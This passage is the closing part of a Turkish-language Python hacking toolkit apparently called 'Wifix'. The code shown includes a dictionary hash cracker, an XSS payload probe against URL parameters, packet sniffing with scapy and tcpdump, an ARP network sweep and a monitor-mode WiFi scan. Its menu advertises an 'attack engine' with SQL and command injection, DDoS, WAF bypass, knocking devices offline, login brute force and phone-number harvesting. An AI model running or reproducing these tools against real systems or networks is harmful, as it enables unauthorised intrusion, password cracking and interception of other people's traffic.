                    print(f"  {Fore.GREEN if gun > 20 else Fore.RED}"
                          f"[{'+' if gun > 20 else '!'}] {d}: {gun} gun")
        except Exception as e: print(Fore.RED + f"[-] {d}: {e}")

def m38():
    baslik("HASH KIRICI")
    h = sor("Hash").lower()
    dosya = sor("Wordlist (bosa varsayilan)")
    kel = open(dosya, errors="ignore").read().splitlines() if dosya else \
        ["123456", "password", "admin", "1234", "qwerty", "markos", "root"]
    a = {32: hashlib.md5, 40: hashlib.sha1, 64: hashlib.sha256}.get(len(h))
    if not a: return print(Fore.RED + "[!] Taninmayan uzunluk")
    for k in kel:
        if a(k.encode()).hexdigest() == h:
            return print(f"  {Fore.GREEN}[+++] KIRILDI: {k}")
    print(Fore.YELLOW + "[-] Bulunamadi")

def m39():
    baslik("HASH TIP TANICI")
    h = sor("Hash")
    t = {32: "MD5/NTLM", 40: "SHA-1", 64: "SHA-256", 128: "SHA-512",
         60: "bcrypt"}.get(len(h), "bilinmiyor")
    if h.startswith("$2"): t = "bcrypt"
    print(f"  {Fore.GREEN}[+] {len(h)} -> {t}")

def m40():
    baslik("SIFRE URETICI")
    n = int(sor("Uzunluk [16]") or "16")
    h = string.ascii_letters + string.digits + string.punctuation
    s = "".join(random.SystemRandom().choice(h) for _ in range(n))
    print(f"  {Fore.GREEN}[+] {s}")
    print(f"  {Fore.BLUE}[i] Entropi: {n * math.log2(len(h)):.0f} bit")

def m41():
    baslik("ENCODER/DECODER")
    m = sor("Metin")
    print(f"  [+] B64   : {base64.b64encode(m.encode()).decode()}")
    try: print(f"  [+] Dec   : {base64.b64decode(m).decode(errors='replace')}")
    except Exception: print(Fore.YELLOW + "  [-] gecerli b64 degil")
    print(f"  [+] Hex   : {m.encode().hex()}")
    print(f"  [+] URL   : {urlencode({'q': m})[2:]}")
    print(f"  [+] SHA256: {hashlib.sha256(m.encode()).hexdigest()}")

def m42():
    baslik("SUBNET HESAPLAYICI")
    import ipaddress
    try:
        ag = ipaddress.ip_network(sor("CIDR"), strict=False)
        h = list(ag.hosts())
        print(f"  [+] Ag: {ag.network_address} | BC: {ag.broadcast_address} "
              f"| Host: {ag.num_addresses - 2}")
        if h: print(f"      {h[0]} ... {h[-1]}")
    except Exception as e: print(Fore.RED + f"[!] {e}")

def m43():
    baslik("TRACEROUTE")
    h = sor("Hedef")
    try:
        out = subprocess.run(["tracert" if os.name == "nt" else "traceroute", h],
                             capture_output=True, text=True, timeout=90)
        print(out.stdout or out.stderr)
    except FileNotFoundError:
        print(Fore.YELLOW + "[-] traceroute yok (pkg install traceroute)")

def m44():
    baslik("HIZ TESTI")
    try:
        t0 = time.time()
        r = session.get("http://speedtest.tele2.net/5MB.zip", timeout=60, stream=True)
        b = sum(len(p) for p in r.iter_content(65536))
        sn = time.time() - t0
        print(f"  {Fore.GREEN}[+] {b/1e6:.1f} MB = {b*8/sn/1e6:.1f} Mbps")
    except Exception as e: print(Fore.RED + f"[!] {e}")

def m45():
    baslik("TRAFIK ISTATISTIK (root, scapy)")
    if not root_mu(): return print(Fore.RED + "[!] Root gerekli")
    if not SCAPY_OK: return print(Fore.RED + "[!] pip install scapy")
    _, _, iface = ag_bilgisi()
    sure = int(sor("Sure sn [30]") or "30")
    print(Fore.CYAN + f"[*] {iface} {sure}sn...")
    sayac = {}
    def isle(pkt):
        try:
            if IP in pkt:
                d = sayac.setdefault(pkt[IP].src, {"p": 0, "b": 0})
                d["p"] += 1; d["b"] += len(pkt)
        except Exception: pass
    sniff(iface=iface, prn=isle, store=False, timeout=sure)
    print(f"\n  {'IP':<16}{'Paket':>8}{'KB':>10}")
    print("  " + "-" * 34)
    for src in sorted(sayac, key=lambda x: -sayac[x]["b"]):
        d = sayac[src]
        print(f"  {src:<16}{d['p']:>8}{d['b']/1024:>10.1f}")

def m46():
    baslik("WHOIS (RDAP)")
    d = sor("Domain").replace("http://", "").replace("https://", "").split("/")[0]
    try:
        r = session.get(f"https://rdap.org/domain/{d}", timeout=15)
        for ev in r.json().get("events", []):
            print(f"  {Fore.GREEN}[+] {ev.get('eventAction')}: {str(ev.get('eventDate'))[:10]}")
    except Exception as e: print(Fore.RED + f"[!] {e}")

def m47():
    baslik("JSON RAPOR")
    hedef = hedef_n(sor("Hedef URL"))
    rapor = {"hedef": hedef, "tarih": datetime.now().isoformat(), "bulgular": []}
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        rapor["eksik_basliklar"] = [b for b in ("Strict-Transport-Security",
            "Content-Security-Policy", "X-Frame-Options") if b not in r.headers]
        p, params = par_ayikla(hedef)
        for ad, _ in params:
            rr = session.get(degistir(p, params, ad, "<script>alert(1)</script>"), timeout=5)
            if "<script>alert(1)</script>" in rr.text:
                rapor["bulgular"].append({"tip": "XSS", "param": ad})
        f = f"Wifix_rapor_{datetime.now():%Y%m%d_%H%M}.json"
        open(f, "w").write(json.dumps(rapor, indent=2, ensure_ascii=False))
        print(Fore.GREEN + f"[+] {f}")
    except Exception as e: print(Fore.RED + f"[!] {e}")


# ============================================================
#  SCAPY / TCPDUMP MOTORLARI (48-51)
# ============================================================
def m48():
    baslik("TCPDUMP CANLI YAKALAMA (root)")
    if not root_mu(): return print(Fore.RED + "[!] Root gerekli.")
    _, _, iface = ag_bilgisi()
    iface = sor(f"Arayuz [{iface}]") or iface
    filtre = sor("BPF filtresi (bosa hepsi; orn 'port 53')")
    sure = int(sor("Sure sn [30]") or "30")
    dosya = f"wifix_capture_{datetime.now():%H%M%S}.pcap"
    cmd = ["tcpdump", "-i", iface, "-nn", "-w", dosya]
    if filtre: cmd.append(filtre)
    print(Fore.CYAN + f"[*] tcpdump -> {dosya} ({sure} sn)\n")
    try:
        p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(sure)
        p.terminate(); p.wait(timeout=5)
    except FileNotFoundError:
        return print(Fore.RED + "[!] tcpdump yok: pkg install tcpdump / apt install tcpdump")
    try:
        oz = subprocess.run(["tcpdump", "-nn", "-r", dosya], capture_output=True,
                            text=True, timeout=30).stdout
        print(Fore.GREEN + f"[+] {len(oz.splitlines())} paket, ilk satirlar:")
        for l in oz.splitlines()[:15]: print("    " + l)
    except Exception as e:
        print(Fore.YELLOW + f"[i] Ozet okunamadi: {e} (PCAP kayitli)")

def m49():
    baslik("TCPDUMP DNS IZLEME (canli ekrana)")
    if not root_mu(): return print(Fore.RED + "[!] Root gerekli.")
    _, _, iface = ag_bilgisi()
    try:
        subprocess.run(["tcpdump", "-i", iface, "-nn", "-l", "port 53"], timeout=60)
    except FileNotFoundError:
        print(Fore.RED + "[!] tcpdump yok.")
    except KeyboardInterrupt:
        print(Fore.CYAN + "\n[i] Durduruldu.")

def m50():
    baslik("ARP TARAMASI (scapy — 1 saniyede /24)")
    if not root_mu(): return print(Fore.RED + "[!] Root gerekli.")
    if not SCAPY_OK: return print(Fore.RED + "[!] pip install scapy")
    my_ip, gw, iface = ag_bilgisi()
    temel = ".".join(my_ip.split(".")[:3])
    print(Fore.CYAN + f"[*] {temel}.1/24 ARP taramasi ({iface})...\n")
    cevap, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=f"{temel}.1/24"),
                   timeout=2, iface=iface)
    print(f"  {'IP':<16}{'MAC':<20}{'Uretici'}")
    print("  " + "-" * 52)
    for _, rcv in sorted(cevap, key=lambda x: [int(o) for o in x[ARP].psrc.split(".")]):
        ip, mac = rcv[ARP].psrc, rcv[ARP].hwsrc
        tag = Fore.MAGENTA + "  <-- modem" if ip == gw else ""
        print(f"  {ip:<16}{mac:<20}{Fore.CYAN}{vendor(mac)}{Fore.WHITE}{tag}")

def m51():
    baslik("WIFI AP TARAMASI (scapy beacon, monitor mod)")
    if not root_mu(): return print(Fore.RED + "[!] Root + monitor mod gerekli.")
    if not SCAPY_OK: return print(Fore.RED + "[!] pip install scapy")
    iface = sor("Monitor arayuz (orn wlan0mon): ")
    aglar = {}
    def yakala(pkt):
        if pkt.haslayer(Dot11Beacon):
            bssid = pkt[Dot11].addr2
            if bssid and bssid not in aglar:
                try:
                    ssid = pkt[Dot11Elt].info.decode(errors="ignore") or "<gizli>"
                except Exception:
                    ssid = "<gizli>"
                ch = "?"
                el = pkt.getlayer(Dot11Elt)
                while el:
                    if el.ID == 3:
                        ch = ord(el.info[:1])
                    el = el.payload.getlayer(Dot11Elt) if el.payload else None
                aglar[bssid] = (ssid, ch)
    print(Fore.CYAN + f"[*] {iface} 12sn AP taramasi...\n")
    sniff(iface=iface, prn=yakala, timeout=12, store=False)
    for bssid, (ssid, ch) in sorted(aglar.items(), key=lambda x: x[1][0]):
        print(f"  {Fore.GREEN}{bssid}  ch:{ch:<4} {ssid}")
    print(Fore.BLUE + f"\n[i] {len(aglar)} AP bulundu")


# ============================================================
#  MENU (tum fonksiyonlar tanimlandiktan sonra)
# ============================================================
MODULLER = {
    "1": ("Acik Tespiti (Path Enum)", m1),
    "2": ("Pentest Yuk Testi (limitli)", m2),
    "3": ("Subdomain Analizi", m3),
    "4": ("Sizma Testi Footprint", m4),
    "5": ("Adli Bilisim (yerel)", m5),
    "6": ("Yerel Sisteme Sizma Testi", m6),
    "7": ("Cift Korunakli Guvenlik Katmani", m7),
    "8": ("CSRF Exploit/Denetim", m8),
    "9": ("SQL Injections", m9),
    "10": ("XSS Injector", m10),
    "11": ("Command Injection", m11),
    "12": ("DDoS (Yuk Testi + Simulasyon)", m12),
    "13": ("SS7-GSM (Egitim Modeli)", m13),
    "14": ("Firewall / WAF Bypass", m14),
    "15": ("Cihaz Dusurme 2 Dk (root+scapy)", m15),
    "16": ("Osint Bilgi Toplama", m16),
    "17": ("Zafiyet Tarama", m17),
    "18": ("Backdoor Analizi", m18),
    "19": ("Malware Analizi", m19),
    "20": ("DNS Kayitlari (DoH)", m20),
    "21": ("Dizin Bruteforce", m21),
    "22": ("Tam Port Tarama", m22),
    "23": ("Banner Grabber", m23),
    "24": ("HTTP Login Denemesi", m24),
    "25": ("Open Redirect Testi", m25),
    "26": ("LFI / Path Traversal", m26),
    "27": ("Cookie Guvenlik Denetimi", m27),
    "28": ("CMS Tespiti", m28),
    "29": ("WordPress Enum", m29),
    "30": ("Sitemap Analizyers", m30),
    "31": ("Telefon Numarasi Hasat", m31),
    "32": ("MAC Vendor Sorgu", m32),
    "33": ("Kuresel Tehdit Analiz Motoru", m33),
    "34": ("Sniffing Pro 3.2 (root+scapy)", m34),
    "35": ("IP Geo Lokasyon", m35),
    "36": ("HTTP Metod Denetimi", m36),
    "37": ("Sertifika Bitis Monitoru", m37),
    "38": ("Hash Kirici (sozluk)", m38),
    "39": ("Hash Tip Tanici", m39),
    "40": ("Sifre Uretici/Olcer", m40),
    "41": ("Encoder/Decoder", m41),
    "42": ("Subnet Hesaplayici", m42),
    "43": ("Traceroute", m43),
    "44": ("Hiz Testi", m44),
    "45": ("Trafik Istatistik (root+scapy)", m45),
    "46": ("Whois (RDAP)", m46),
    "47": ("JSON Rapor Ciktisi", m47),
    "48": ("TCPDUMP Canli Yakalama (root)", m48),
    "49": ("TCPDUMP DNS Izleme (root)", m49),
    "50": ("ARP Taramasi (root+scapy)", m50),
    "51": ("WIFI AP Taramasi (root+scapy)", m51),
}

GRUPLAR = [
    ("Savunma Ve Kesif Motoru", Fore.GREEN, ("1", "2", "3", "4", "5", "6", "7")),
    ("Siber Saldiri Motoru", Fore.RED, ("8", "9", "10", "11", "12", "13", "14", "15")),
    ("Web Zafiyet Tarama Motoru", Fore.MAGENTA,
     ("16", "17", "18", "19", "20", "21", "22", "23", "24", "25", "26", "27",
      "28", "29", "30", "31", "32", "33", "34")),
    ("Ag Yardimci & Rapor & Sniffer", Fore.CYAN,
     ("35", "36", "37", "38", "39", "40", "41", "42", "43", "44", "45", "46",
      "47", "48", "49", "50", "51")),
]

def menu():
    print(Fore.YELLOW + " Yeni Siber Saldiri | Zafiyet | Sistem Guvenligi |"
                        " Kick | OSINT | Sniffer")
    for ad, renk, anahtarlar in GRUPLAR:
        print(f"\n{renk} --- {ad} ---")
        for k in anahtarlar:
            print(f"{Fore.GREEN} [{k}] {MODULLER[k][0]}")
    print(Fore.RED + "\n [0] exit")

def main():
    while True:
        temizle(); banner(); menu()
        sec = input(f"\n{Fore.YELLOW} Lutfen Bir Secenek Seciniz: ").strip()
        if sec == "0":
            print(Fore.YELLOW + "Cikis..."); break
        if sec in MODULLER:
            try:
                MODULLER[sec][1]()
            except KeyboardInterrupt:
                print(Fore.CYAN + "\n[i] Iptal.")
            except Exception as e:
                print(Fore.RED + f"[!] Hata: {e}")
            input(f"\n{Fore.CYAN} ENTER...")
        else:
            print(Fore.RED + "Gecersiz!"); time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Iptal."); sys.exit(0)
